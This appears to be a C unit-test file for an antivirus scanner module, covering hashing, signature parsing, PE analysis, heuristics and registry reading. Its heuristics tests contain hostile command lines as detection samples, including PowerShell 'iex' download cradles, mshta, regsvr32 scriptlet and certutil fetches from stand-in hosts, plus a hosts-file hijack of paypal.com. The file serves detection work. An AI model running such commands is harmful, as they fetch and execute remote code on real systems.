/* M073 unit tests: hashes, signature database (all formats), PE parser, heuristics, registry reader. */
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <psre/m073/hash.h>
#include <psre/m073/heur.h>
#include <psre/m073/pe.h>
#include <psre/m073/reg.h>
#include <psre/m073/sigdb.h>

static uint64_t allocated, freed;

void *psre_m073_alloc(uint64_t bytes) {
    allocated += bytes;
    return malloc(bytes);
}

void psre_m073_free(void *block, uint64_t bytes) {
    freed += bytes;
    free(block);
}

static const char eicar[] = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

static void hex_of(const uint8_t *b, uint32_t n, char *out) {
    psre_hash_hex(b, n, out);
}

static void test_hashes(void) {
    uint8_t out[32];
    char hex[65];
    psre_md5_t m;
    psre_md5_init(&m);
    psre_md5_update(&m, "abc", 3);
    psre_md5_final(&m, out);
    hex_of(out, 16, hex);
    assert(strcmp(hex, "900150983cd24fb0d6963f7d28e17f72") == 0);
    psre_sha1_t s1;
    psre_sha1_init(&s1);
    psre_sha1_update(&s1, "abc", 3);
    psre_sha1_final(&s1, out);
    hex_of(out, 20, hex);
    assert(strcmp(hex, "a9993e364706816aba3e25717850c26c9cd0d89d") == 0);
    psre_sha256_t s2;
    psre_sha256_init(&s2);
    const char *two = "abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq";
    for (size_t i = 0; i < strlen(two); ++i) { /* byte by byte: exercises the block buffer */
        psre_sha256_update(&s2, two + i, 1);
    }
    psre_sha256_final(&s2, out);
    hex_of(out, 32, hex);
    assert(strcmp(hex, "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1") == 0);
    /* one million 'a' (FIPS 180 test vector) */
    static char million[1000000];
    memset(million, 'a', sizeof(million));
    psre_sha256_init(&s2);
    psre_sha256_update(&s2, million, sizeof(million));
    psre_sha256_final(&s2, out);
    hex_of(out, 32, hex);
    assert(strcmp(hex, "cdc76e5c9914fb9281a1c7e284d73e67f1809a48a497200e046d39ccc7112cd0") == 0);
    psre_md5_init(&m);
    psre_md5_update(&m, eicar, strlen(eicar));
    psre_md5_final(&m, out);
    hex_of(out, 16, hex);
    assert(strcmp(hex, "44d88612fea8a8f36de82e1278abb02f") == 0);
    uint8_t parsed[4];
    assert(psre_hash_parse_hex("DEADbeef", 8, parsed, 4) && parsed[0] == 0xDE && parsed[3] == 0xEF);
    assert(!psre_hash_parse_hex("DEADbeeg", 8, parsed, 4));
    assert(!psre_hash_parse_hex("DEAD", 4, parsed, 4));
}

static const char *match(const char *data, size_t n) {
    return psre_sigdb_match((const uint8_t *)data, n, 0);
}

static void sha256_hex(const void *d, size_t n, char *hex) {
    psre_sha256_t c;
    uint8_t out[32];
    psre_sha256_init(&c);
    psre_sha256_update(&c, d, n);
    psre_sha256_final(&c, out);
    hex_of(out, 32, hex);
}

static void test_sigdb(void) {
    psre_sigdb_reset();
    assert(psre_sigdb_source_count() == 3u); /* built-in hdb, hsb, ndb */
    assert(psre_sigdb_rebuild());
    const psre_sigdb_stats_t *st = psre_sigdb_get_stats();
    assert(st->built && st->file_hashes[0] == 1 && st->file_hashes[1] == 1 && st->file_hashes[2] == 1);
    assert(st->patterns == 1 && st->malformed == 0 && st->unsupported == 0);
    assert(strcmp(match(eicar, strlen(eicar)), "Eicar-Test-Signature.Body") == 0);
    char padded[200];
    snprintf(padded, sizeof(padded), "%s\r\n", eicar);
    assert(match(padded, strlen(padded)));
    static char late[512];
    memset(late, ' ', 300); /* EICAR starting after byte 256: outside the signature's offset 0,256 */
    memcpy(late + 300, eicar, strlen(eicar));
    assert(!match(late, 300 + strlen(eicar)));

    static char ndb[] = "# comment\n"
                        "\n"
                        "T.Gap:0:*:41424344{2-4}4546*5859\n"
                        "T.Alt:0:*:6162(63|64|65)6667\n"
                        "T.Nib:0:*:7a7a3?7a7a\n"
                        "T.NibHi:0:*:7171?27171\n"
                        "T.Skip:0:*:6a6b??6c6d\n"
                        "T.Abs:0:4:31323334\n"
                        "T.AbsRange:0:2,3:73746172\n"
                        "T.EOF:0:EOF-4:656e6421\n"
                        "T.PE:1:*:504544415441\n"
                        "T.EP:1:EP+0:9090cc\n"
                        "T.Elf:6:*:454c4644415441\n"
                        "T.Slow:0:*:7e??7e\n"
                        "T.Bracket:0:*:6d6e[1-2]6f70\n"
                        "T.LeftGap:0:*:7878*7979{-2}7a7a\n"
                        "U.Html:3:*:3c68746d6c3e\n"
                        "U.Neg:0:*:4142!(43)\n"
                        "U.Sect:1:S1+0:4142\n"
                        "U.Bound:0:*:4142(B)4344\n"
                        "U.Mixed:0:*:41(42|4344)45\n"
                        "M.Short:0:*\n"
                        "M.BadTarget:x:*:4142\n"
                        "U.Edge:0:*:*4142\n";
    static char hdb[] = "098f6bcd4621d373cade4e832627b4f6:4:T.Md5Test\n"
                        "098f6bcd4621d373cade4e832627b4f6:5:T.Md5WrongSize\n"
                        "ad0234829205b9033196ba818f7a872b:*:T.Md5AnySize\n" /* "test2" */
                        "zz8f6bcd4621d373cade4e832627b4f6:4:M.BadHex\n"
                        "098f6bcd:4:M.ShortHash\n"
                        "098f6bcd4621d373cade4e832627b4f6:4\n";
    static char hsb[512];
    char h_test3[65];
    sha256_hex("test3", 5, h_test3);
    snprintf(hsb, sizeof(hsb),
             "%s:5:T.Sha256Test\n"
             "1ff2b3704aede04eecb51e50ca698efd50a1379b:5:T.Sha1Test\n" /* sha1("test4") */
             "%s:5:T.Sha256Dup:73\n",
             h_test3, h_test3);
    static char fp[] = "ad0234829205b9033196ba818f7a872b:5:allowed\n";
    static char ign[] = "T.Ignored\nmain.ndb:12:T.IgnoredOld\n";
    static char ndb2[] = "T.Ignored:0:*:69676e6f726564\nT.IgnoredOld:0:*:6f6c64696700\n";
    static char mdb[] =
        "512:1e3a8a0a8f6ba1e0e46e2e48e98d11c3:T.Section\n*:00000000000000000000000000000000:T.AnySection\n";
    static char unknown[] = "whatever\n";
    assert(psre_sigdb_add_source("t.ndb", ndb, strlen(ndb), false));
    assert(psre_sigdb_add_source("t.hdb", hdb, strlen(hdb), false));
    assert(psre_sigdb_add_source("T.HSB", hsb, strlen(hsb), true)); /* extension is case-insensitive */
    assert(psre_sigdb_add_source("t.fp", fp, strlen(fp), false));
    assert(psre_sigdb_add_source("t.ign2", ign, strlen(ign), false));
    assert(psre_sigdb_add_source("t2.ndb", ndb2, strlen(ndb2), false));
    assert(psre_sigdb_add_source("t.mdb", mdb, strlen(mdb), false));
    assert(psre_sigdb_add_source("notes.txt", unknown, strlen(unknown), false));
    assert(psre_sigdb_rebuild());
    st = psre_sigdb_get_stats();
    assert(st->sources == 11u);
    assert(st->file_hashes[0] == 1u + 3u && st->file_hashes[1] == 2u && st->file_hashes[2] == 1u + 2u);
    assert(st->allow_hashes == 1u && st->ignored_names == 2u && st->unknown_sources == 1u);
    assert(st->section_hashes[0] == 2u);
    assert(st->patterns == 1u + 14u + 2u);
    assert(st->unsupported == 6u);    /* Html, Neg, Sect, Bound, Mixed, Edge */
    assert(st->malformed == 2u + 3u); /* ndb: Short, BadTarget; hdb: BadHex, ShortHash, no name */
    (void)st;

    /* patterns */
    assert(strcmp(match("..ABCDzzEFqqqqXY", 16), "T.Gap") == 0);
    assert(strcmp(match("ABCDzzzzEFXY", 12), "T.Gap") == 0);
    assert(!match("ABCDzEFXY", 9));      /* gap too short */
    assert(!match("ABCDzzzzzEFXY", 13)); /* gap too long */
    assert(strcmp(match("abefg abdfg", 11), "T.Alt") == 0);
    assert(!match("abffg", 5));
    assert(strcmp(match("zz7zz", 5), "T.Nib") == 0); /* '7' = 0x37 */
    assert(!match("zzGzz", 5));
    assert(strcmp(match("qq\"qq", 5), "T.NibHi") == 0); /* 0x22 */
    assert(strcmp(match("jk!lm", 5), "T.Skip") == 0);
    assert(!match("jklm", 4));
    assert(strcmp(match("xxxx1234", 8), "T.Abs") == 0);
    assert(!match("xxx1234", 7));
    assert(strcmp(match("..start", 7), "T.AbsRange") == 0);
    assert(strcmp(match(".....start", 10), "T.AbsRange") == 0);
    assert(!match("......start", 11));
    assert(strcmp(match("the end!", 8), "T.EOF") == 0);
    assert(!match("end! the", 8));
    assert(!match("PEDATA", 6)); /* target 1 needs a PE file */
    assert(strcmp(match("\x7f"
                        "ELF....ELFDATA",
                        15),
                  "T.Elf") == 0);
    assert(!match("ELFDATA", 7));
    assert(strcmp(match("..~x~..", 7), "T.Slow") == 0);
    assert(strcmp(match("mn.op", 5), "T.Bracket") == 0);
    assert(strcmp(match("mn..op", 6), "T.Bracket") == 0);
    assert(!match("mn...op", 7));
    assert(strcmp(match("xx------yy.zz", 13), "T.LeftGap") == 0);
    assert(!match("ignored", 7)); /* .ign2 */
    assert(!match("oldig", 6));   /* old .ign format, with the NUL */
    assert(psre_sigdb_ignored("T.Ignored") && !psre_sigdb_ignored("T.Gap"));

    /* hash lookups */
    uint8_t h[32];
    bool need[PSRE_HASH_KINDS], allowed;
    psre_md5_t m;
    psre_md5_init(&m);
    psre_md5_update(&m, "test", 4);
    psre_md5_final(&m, h);
    psre_sigdb_hashes_needed(4, need);
    assert(need[PSRE_HASH_MD5] && need[PSRE_HASH_SHA256] == false); /* sha256 table has no '*' entries */
    assert(strcmp(psre_sigdb_lookup(PSRE_HASH_MD5, h, 4, &allowed), "T.Md5Test") == 0 && !allowed);
    assert(strcmp(psre_sigdb_lookup(PSRE_HASH_MD5, h, 5, &allowed), "T.Md5WrongSize") == 0);
    assert(!psre_sigdb_lookup(PSRE_HASH_MD5, h, 6, &allowed));
    psre_md5_init(&m);
    psre_md5_update(&m, "test2", 5);
    psre_md5_final(&m, h);
    assert(!psre_sigdb_lookup(PSRE_HASH_MD5, h, 5, &allowed) && allowed); /* allow list wins */
    assert(strcmp(psre_sigdb_lookup(PSRE_HASH_MD5, h, 77, &allowed), "T.Md5AnySize") == 0 && !allowed);
    psre_sigdb_hashes_needed(123456, need);
    assert(need[PSRE_HASH_MD5]); /* a '*' MD5 signature exists */
    psre_sigdb_hashes_needed_exact(123456, need);
    assert(!need[PSRE_HASH_MD5] && !need[PSRE_HASH_SHA1] && !need[PSRE_HASH_SHA256]);
    psre_sigdb_hashes_needed_exact(5, need);
    assert(need[PSRE_HASH_SHA256] && need[PSRE_HASH_SHA1]);
    assert(psre_hash_parse_hex(h_test3, 64, h, 32));
    assert(strcmp(psre_sigdb_lookup(PSRE_HASH_SHA256, h, 5, &allowed), "T.Sha256Test") == 0);
    psre_sha1_t s1;
    psre_sha1_init(&s1);
    psre_sha1_update(&s1, "test4", 5);
    psre_sha1_final(&s1, h);
    assert(strcmp(psre_sigdb_lookup(PSRE_HASH_SHA1, h, 5, &allowed), "T.Sha1Test") == 0);
    assert(psre_sigdb_has_section_hashes());
    psre_sigdb_section_hashes_needed(512, need);
    assert(need[PSRE_HASH_MD5]);
    memset(h, 0, sizeof(h));
    assert(strcmp(psre_sigdb_lookup_section(PSRE_HASH_MD5, h, 4096), "T.AnySection") == 0);

    /* many random entries: sorting and binary search */
    enum {
        N = 20000
    };

    static char big[N * 60];
    static uint8_t keys[N][16];
    size_t len = 0;
    srand(7);
    for (int i = 0; i < N; ++i) {
        char hx[33];
        for (int k = 0; k < 16; ++k) {
            keys[i][k] = (uint8_t)rand();
        }
        hex_of(keys[i], 16, hx);
        len += (size_t)sprintf(big + len, "%s:%d:R.%d\n", hx, 1000 + i % 50, i);
    }
    psre_sigdb_reset();
    assert(psre_sigdb_add_source("big.hdb", big, len, false));
    assert(psre_sigdb_rebuild());
    assert(psre_sigdb_get_stats()->file_hashes[0] == N + 1u); /* + the built-in EICAR MD5 */
    for (int i = 0; i < N; i += 7) {
        char want[16];
        snprintf(want, sizeof(want), "R.%d", i);
        const char *got = psre_sigdb_lookup(PSRE_HASH_MD5, keys[i], 1000u + (unsigned)(i % 50), &allowed);
        assert(got && strcmp(got, want) == 0);
        assert(!psre_sigdb_lookup(PSRE_HASH_MD5, keys[i], 999, &allowed));
    }
    assert(psre_sigdb_pattern_ok("4142??43*44{1-2}45(46|47)") && !psre_sigdb_pattern_ok("41") == false);
    assert(!psre_sigdb_pattern_ok("4") && !psre_sigdb_pattern_ok("*41") &&
           !psre_sigdb_pattern_ok("41{2-1}42"));
    psre_sigdb_reset();
    assert(freed > 0);
}

static void build_pe(uint8_t *b, size_t n, uint32_t chars, uint32_t entry) {
    memset(b, 0, n);
    b[0] = 'M';
    b[1] = 'Z';
    b[0x3C] = 0x80;
    memcpy(b + 0x80, "PE\0\0", 4);
    b[0x84] = 0x4C;
    b[0x85] = 0x01;
    b[0x86] = 1; /* one section */
    b[0x94] = 0xE0;
    b[0x98] = 0x0B;
    b[0x99] = 0x01;
    memcpy(b + 0x98 + 16, &entry, 4);
    uint8_t *s = b + 0x98 + 0xE0;
    memcpy(s, "UPX0\0\0\0\0", 8);
    uint32_t vs = 0x200, va = 0x1000, rs = 0x200, ro = 0x400;
    memcpy(s + 8, &vs, 4);
    memcpy(s + 12, &va, 4);
    memcpy(s + 16, &rs, 4);
    memcpy(s + 20, &ro, 4);
    memcpy(s + 36, &chars, 4);
}

static void test_pe(void) {
    static uint8_t b[0x600];
    psre_pe_info_t pe;
    build_pe(b, sizeof(b), 0x60000020, 0x1010);
    assert(psre_pe_parse(b, sizeof(b), &pe) && pe.is_pe && !pe.pe64 && pe.section_count == 1);
    assert(pe.entry_in_section && pe.entry_offset == 0x410 && !pe.wx_section && pe.upx);
    build_pe(b, sizeof(b), 0xE0000020, 0x9000);
    assert(psre_pe_parse(b, sizeof(b), &pe) && pe.wx_section && !pe.entry_in_section);
    assert(psre_pe_parse(b, 0x100, &pe) && pe.is_pe && pe.sections_truncated); /* headers cut short */
    b[0x80] = 'X';
    assert(!psre_pe_parse(b, sizeof(b), &pe));
    assert(!psre_pe_parse((const uint8_t *)"MZ", 2, &pe));
    b[0x3C] = 0xFF;
    b[0x3D] = 0xFF;
    b[0x3E] = 0xFF;
    b[0x3F] = 0x7F; /* e_lfanew far outside the data */
    assert(!psre_pe_parse(b, sizeof(b), &pe));
    assert(psre_is_elf((const uint8_t *)"\x7f"
                                        "ELF",
                       4) &&
           !psre_is_elf((const uint8_t *)"ELF", 3));
    assert(psre_is_macho((const uint8_t *)"\xcf\xfa\xed\xfe", 4));

    /* PE section hash signature through the database */
    build_pe(b, sizeof(b), 0x60000020, 0x1010);
    memset(b + 0x400, 0x5A, 0x200);
    psre_md5_t m;
    uint8_t h[16];
    char hx[33], line[128];
    psre_md5_init(&m);
    psre_md5_update(&m, b + 0x400, 0x200);
    psre_md5_final(&m, h);
    hex_of(h, 16, hx);
    snprintf(line, sizeof(line), "512:%s:T.Sect\n", hx);
    psre_sigdb_reset();
    assert(psre_sigdb_add_source("s.mdb", line, strlen(line), false));
    assert(psre_sigdb_rebuild());
    assert(strcmp(psre_sigdb_lookup_section(PSRE_HASH_MD5, h, 512), "T.Sect") == 0);
    static const char ep[] = "T.EP:1:EP+0,2:5a5a5a\n";
    assert(psre_sigdb_add_source("e.ndb", ep, strlen(ep), false));
    assert(psre_sigdb_rebuild());
    assert(psre_pe_parse(b, sizeof(b), &pe));
    assert(strcmp(psre_sigdb_match(b, sizeof(b), &pe), "T.EP") == 0);
    psre_sigdb_reset();
}

static void test_heur(void) {
    psre_heur_hit_t h;
    assert(psre_heur_check_name("C:\\Users\\a\\Downloads\\Invoice.PDF.exe", 10, &h) &&
           h.severity == PSRE_SEV_HIGH);
    assert(strcmp(h.name, "PSRE.Heur.DoubleExtension") == 0);
    assert(psre_heur_check_name("C:\\x\\photo.jpg      .scr", 10, &h) &&
           strcmp(h.name, "PSRE.Heur.HiddenExtension") == 0);
    assert(!psre_heur_check_name("C:\\x\\setup.exe", 10, &h));
    assert(!psre_heur_check_name("C:\\x\\archive.tar.gz", 10, &h));
    assert(!psre_heur_check_name("C:\\x\\v1.2.exe", 10, &h)); /* "2" is no document extension */
    assert(psre_heur_check_name("C:\\Users\\a\\AppData\\Roaming\\x.exe", 1, &h) &&
           h.severity == PSRE_SEV_MEDIUM);
    assert(!psre_heur_check_name("C:\\Users\\a\\AppData\\Roaming\\Vendor\\x.exe", 1, &h));
    assert(!psre_heur_check_name("C:\\Users\\a\\AppData\\LocalLow\\x.exe", 1, &h));
    assert(psre_heur_check_name("C:\\ProgramData\\svc.exe", 1, &h) && h.severity == PSRE_SEV_MEDIUM);
    assert(!psre_heur_check_name("C:\\ProgramData\\Vendor\\svc.exe", 1, &h));
    assert(psre_heur_check_name("C:\\Windows\\Temp\\a.exe", 1, &h) && h.severity == PSRE_SEV_LOW);
    assert(psre_heur_check_name("C:\\Users\\Public\\Music\\a.ps1", 1, &h) && h.severity == PSRE_SEV_MEDIUM);
    assert(psre_heur_check_name("C:\\$Recycle.Bin\\S-1\\$R1.exe", 1, &h) && h.severity == PSRE_SEV_LOW);
    const char *st = "C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\";
    char p[256];
    snprintf(p, sizeof(p), "%sx.bat", st);
    assert(psre_heur_check_name(p, 1, &h) && h.severity == PSRE_SEV_MEDIUM);
    snprintf(p, sizeof(p), "%sApp.lnk", st);
    assert(psre_heur_check_name(p, 1, &h) && h.severity == PSRE_SEV_INFO);
    snprintf(p, sizeof(p), "%sdesktop.ini", st);
    assert(!psre_heur_check_name(p, 1, &h));
    assert(psre_heur_executable_ext("A.EXE") && psre_heur_executable_ext("x.ps1") &&
           !psre_heur_executable_ext("a.txt"));

    static uint8_t b[0x600];
    psre_pe_info_t pe;
    build_pe(b, sizeof(b), 0x60000020, 0x1010);
    psre_pe_parse(b, sizeof(b), &pe);
    assert(psre_heur_check_content("C:\\a\\cv.docx", b, sizeof(b), sizeof(b), &pe, &h) &&
           strcmp(h.name, "PSRE.Heur.DisguisedExecutable") == 0);
    assert(psre_heur_check_content("C:\\a\\x.exe", b, sizeof(b), sizeof(b), &pe, &h) &&
           h.severity == PSRE_SEV_LOW); /* UPX */
    build_pe(b, sizeof(b), 0x60000020, 0x9000);
    memcpy(b + 0x98 + 0xE0, ".text\0\0\0", 8);
    psre_pe_parse(b, sizeof(b), &pe);
    assert(psre_heur_check_content("C:\\a\\x.exe", b, sizeof(b), sizeof(b), &pe, &h) &&
           h.severity == PSRE_SEV_MEDIUM); /* entry point outside sections */
    build_pe(b, sizeof(b), 0x60000020, 0x1010);
    memcpy(b + 0x98 + 0xE0, ".text\0\0\0", 8);
    psre_pe_parse(b, sizeof(b), &pe);
    assert(!psre_heur_check_content("C:\\a\\x.exe", b, sizeof(b), sizeof(b), &pe, &h));
    const char *ar = "[AutoRun]\r\nOpen=evil.exe\r\n";
    assert(psre_heur_check_content("E:\\autorun.inf", (const uint8_t *)ar, strlen(ar), strlen(ar), 0, &h));
    assert(
        !psre_heur_check_content("E:\\sub\\autorun.inf", (const uint8_t *)ar, strlen(ar), strlen(ar), 0, &h));
    const char *icon = "[autorun]\r\nicon=drive.ico\r\nlabel=Data\r\n";
    assert(!psre_heur_check_content("E:\\autorun.inf", (const uint8_t *)icon, strlen(icon), strlen(icon), 0,
                                    &h));

    char r[PSRE_HEUR_DETAIL_MAX];
    assert(psre_heur_check_command("powershell -w hidden -c iex(new-object net.webclient)", r) ==
           PSRE_SEV_HIGH);
    assert(psre_heur_check_command("\"C:\\Program Files\\Internet Explorer\\iexplore.exe\"", r) ==
           PSRE_SEV_INFO);
    assert(psre_heur_check_command("mshta http://evil/x.hta", r) == PSRE_SEV_HIGH);
    assert(psre_heur_check_command("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll", r) == PSRE_SEV_HIGH);
    assert(psre_heur_check_command("certutil -urlcache -f http://x a.exe", r) == PSRE_SEV_HIGH);
    assert(psre_heur_check_command("wscript.exe C:\\x\\a.vbs", r) == PSRE_SEV_MEDIUM);
    assert(psre_heur_check_command("C:\\Users\\a\\AppData\\Local\\Temp\\x.exe", r) == PSRE_SEV_MEDIUM);
    assert(psre_heur_check_command("%TEMP%\\x.exe /q", r) == PSRE_SEV_MEDIUM);
    assert(psre_heur_check_command("rundll32 C:\\ProgramData\\x.dll,Start", r) == PSRE_SEV_MEDIUM);
    assert(psre_heur_check_command("C:\\Users\\a\\AppData\\Roaming\\upd.exe -s", r) == PSRE_SEV_MEDIUM);
    assert(psre_heur_check_command(
               "\"C:\\Users\\a\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background", r) ==
           PSRE_SEV_INFO);
    assert(psre_heur_check_command("C:\\Windows\\system32\\SecurityHealthSystray.exe", r) == PSRE_SEV_INFO);

    assert(psre_heur_is_task_file("C:\\Windows\\System32\\Tasks\\x") &&
           !psre_heur_is_task_file("C:\\Tasks\\x"));
    assert(psre_heur_is_hosts_file("C:\\WINDOWS\\system32\\drivers\\etc\\HOSTS") &&
           !psre_heur_is_hosts_file("C:\\Windows\\System32\\drivers\\etc\\hosts.bak"));
    const char *hosts = "# comment microsoft.com\n127.0.0.1 localhost\n::1 localhost\n10.0.0.5 nas.home\n";
    assert(!psre_heur_check_hosts((const uint8_t *)hosts, strlen(hosts), &h));
    const char *bad = "127.0.0.1 localhost\n1.2.3.4   www.paypal.com   paypal.com # x\n";
    assert(psre_heur_check_hosts((const uint8_t *)bad, strlen(bad), &h) &&
           strstr(h.detail, "www.paypal.com"));
    const char *xml = "<Task><Exec><Command>C:\\Windows\\Temp\\a.exe</Command></Exec></Task>";
    assert(psre_heur_check_task("C:\\Windows\\System32\\Tasks\\t", (const uint8_t *)xml, strlen(xml), &h) &&
           h.severity == PSRE_SEV_MEDIUM);
    const char *ok = "<Task><Exec><Command>%windir%\\system32\\defrag.exe</Command><Arguments>-c</"
                     "Arguments></Exec></Task>";
    assert(!psre_heur_check_task("C:\\Windows\\System32\\Tasks\\t", (const uint8_t *)ok, strlen(ok), &h));
    assert(!psre_heur_check_task("C:\\Windows\\System32\\Tasks\\t", (const uint8_t *)"<Task/>", 7, &h));
    assert(strcmp(psre_severity_name(PSRE_SEV_HIGH), "High") == 0);
}

typedef struct {
    uint8_t *data;
    size_t size;
    unsigned reads;
} mem_hive_t;

static bool mem_read(void *ctx, uint64_t off, void *buf, uint32_t len) {
    mem_hive_t *m = ctx;
    ++m->reads;
    if (off + len > m->size) {
        return false;
    }
    memcpy(buf, m->data + off, len);
    return true;
}

static mem_hive_t load_gz(const char *name) {
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "gzip -dc '%s/%s'", getenv("M073_DIR") ? getenv("M073_DIR") : ".", name);
    FILE *f = popen(cmd, "r");
    assert(f);
    mem_hive_t m = {malloc(4u << 20), 0, 0};
    m.size = fread(m.data, 1, 4u << 20, f);
    pclose(f);
    assert(m.size > 4096);
    return m;
}

typedef struct {
    char names[8][64], texts[8][256];
    int n;
} values_t;

static bool collect(void *ctx, const char *name, uint32_t type, const char *text) {
    values_t *v = ctx;
    (void)type;
    if (v->n < 8) {
        snprintf(v->names[v->n], 64, "%s", name);
        snprintf(v->texts[v->n], 256, "%s", text);
        ++v->n;
    }
    return true;
}

static bool count_keys(void *ctx, const char *name, uint32_t key) {
    (void)name;
    (void)key;
    ++*(int *)ctx;
    return true;
}

static void test_reg(void) {
    mem_hive_t sw = load_gz("software.hive.gz");
    psre_reg_hive_t h;
    assert(psre_reg_open(&h, mem_read, &sw, sw.size));
    uint32_t key;
    assert(psre_reg_find_key(&h, "Microsoft\\Windows\\CurrentVersion\\Run", &key));
    assert(psre_reg_find_key(&h, "microsoft\\WINDOWS\\currentversion\\run", &key)); /* case-insensitive */
    values_t v = {0};
    assert(psre_reg_values(&h, key, collect, &v) && v.n == 2);
    assert(strcmp(v.names[0], "SecurityHealth") == 0 && strstr(v.texts[0], "SecurityHealthSystray.exe"));
    assert(strcmp(v.names[1], "Updater") == 0 && strstr(v.texts[1], "-enc"));
    char text[PSRE_REG_TEXT_MAX];
    assert(psre_reg_find_key(&h, "Microsoft\\Windows NT\\CurrentVersion\\Winlogon", &key));
    assert(psre_reg_get_string(&h, key, "Userinit", text, sizeof(text)) &&
           strcmp(text, "C:\\Windows\\system32\\userinit.exe,") == 0);
    assert(!psre_reg_get_string(&h, key, "Missing", text, sizeof(text)) && text[0] == 0);
    assert(psre_reg_find_key(&h, "Microsoft", &key));
    int subkeys = 0;
    assert(psre_reg_subkeys(&h, key, count_keys, &subkeys) && subkeys == 302); /* 300 fillers + 2 */
    assert(psre_reg_find_key(&h, "Microsoft\\Filler299", &key));
    assert(!psre_reg_find_key(&h, "Microsoft\\Filler300", &key));
    assert(!psre_reg_find_key(&h, "Nope\\Run", &key));
    /* damaged hives fail cleanly */
    mem_hive_t broken = sw;
    broken.data = malloc(sw.size);
    memcpy(broken.data, sw.data, sw.size);
    broken.data[0] = 'x';
    assert(!psre_reg_open(&h, mem_read, &broken, broken.size));
    memcpy(broken.data, sw.data, sw.size);
    srand(11);
    for (int round = 0; round < 200; ++round) { /* random corruption: must never crash */
        memcpy(broken.data, sw.data, sw.size);
        for (int k = 0; k < 64; ++k) {
            broken.data[4096 + (size_t)rand() % (sw.size - 4096)] = (uint8_t)rand();
        }
        if (psre_reg_open(&h, mem_read, &broken, broken.size) &&
            psre_reg_find_key(&h, "Microsoft\\Windows\\CurrentVersion\\Run", &key)) {
            values_t junk = {0};
            (void)psre_reg_values(&h, key, collect, &junk);
        }
        if (psre_reg_open(&h, mem_read, &broken, broken.size) && psre_reg_find_key(&h, "Microsoft", &key)) {
            int n = 0;
            (void)psre_reg_subkeys(&h, key, count_keys, &n);
        }
    }
    free(broken.data);
    mem_hive_t nt = load_gz("ntuser.hive.gz");
    assert(psre_reg_open(&h, mem_read, &nt, nt.size));
    assert(psre_reg_find_key(&h, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", &key));
    values_t u = {0};
    assert(psre_reg_values(&h, key, collect, &u) && u.n == 2 && strstr(u.texts[1], "syshelper.exe"));
    free(sw.data);
    free(nt.data);
}

static void fuzz_sigdb(void) {
    /* random lines must never crash the parser or the matcher */
    static char text[1 << 16];
    static uint8_t data[4096];
    srand(3);
    const char alphabet[] = "0123456789abcdef?*{}[]()|!-,:;EOFP+\n";
    for (int round = 0; round < 300; ++round) {
        size_t n = 0;
        n += (size_t)sprintf(text, "F%d:0:*:", round);
        size_t len = 4u + (size_t)rand() % 60u;
        for (size_t i = 0; i < len; ++i) {
            text[n++] = alphabet[rand() % (int)(sizeof(alphabet) - 1)];
        }
        text[n++] = '\n';
        psre_sigdb_reset();
        assert(psre_sigdb_add_source("f.ndb", text, n, false));
        assert(psre_sigdb_rebuild());
        for (size_t i = 0; i < sizeof(data); ++i) {
            data[i] = (uint8_t)("0123456789abcdef"[rand() % 16]);
        }
        (void)psre_sigdb_match(data, sizeof(data), 0);
    }
    psre_sigdb_reset();
}

int main(void) {
    test_hashes();
    test_sigdb();
    test_pe();
    test_heur();
    test_reg();
    fuzz_sigdb();
    puts("M073 unit tests passed");
    return 0;
}
